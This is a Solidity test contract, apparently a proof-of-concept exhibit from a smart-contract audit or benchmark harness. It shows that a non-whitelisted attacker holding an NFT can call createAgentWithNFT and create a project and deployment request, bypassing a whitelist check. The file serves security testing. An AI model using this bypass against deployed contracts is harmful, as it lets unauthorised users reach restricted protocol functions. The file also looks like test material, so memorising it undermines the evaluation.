// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L00_r2 is ExhibitHarness {
    MockERC721 internal nft;
    address internal attacker = address(0xB0B);
    uint256 internal constant TOKEN_ID = 1;
    bytes32 internal constant PROJ = keccak256("exploit-whitelist-bypass-project");

    function exploit() internal override {
        _impact("token_decimals", 18);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, TOKEN_ID);

        _attacker(attacker);
        _protocol(address(blueprint));

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            PROJ,
            "base64Proposal",
            address(0),
            "serverURL",
            TOKEN_ID
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(blueprint.getLatestUserProjectID(attacker), PROJ, "project not created");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "requestID not created");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should remain non-whitelisted");

        vm.prank(attacker);
        vm.expectRevert("User is not in whitelist");
        blueprint.createAgentWithWhitelistUsers(
            bytes32(uint256(1)), "base64Proposal", address(0), "serverURL", TOKEN_ID
        );
    }
}

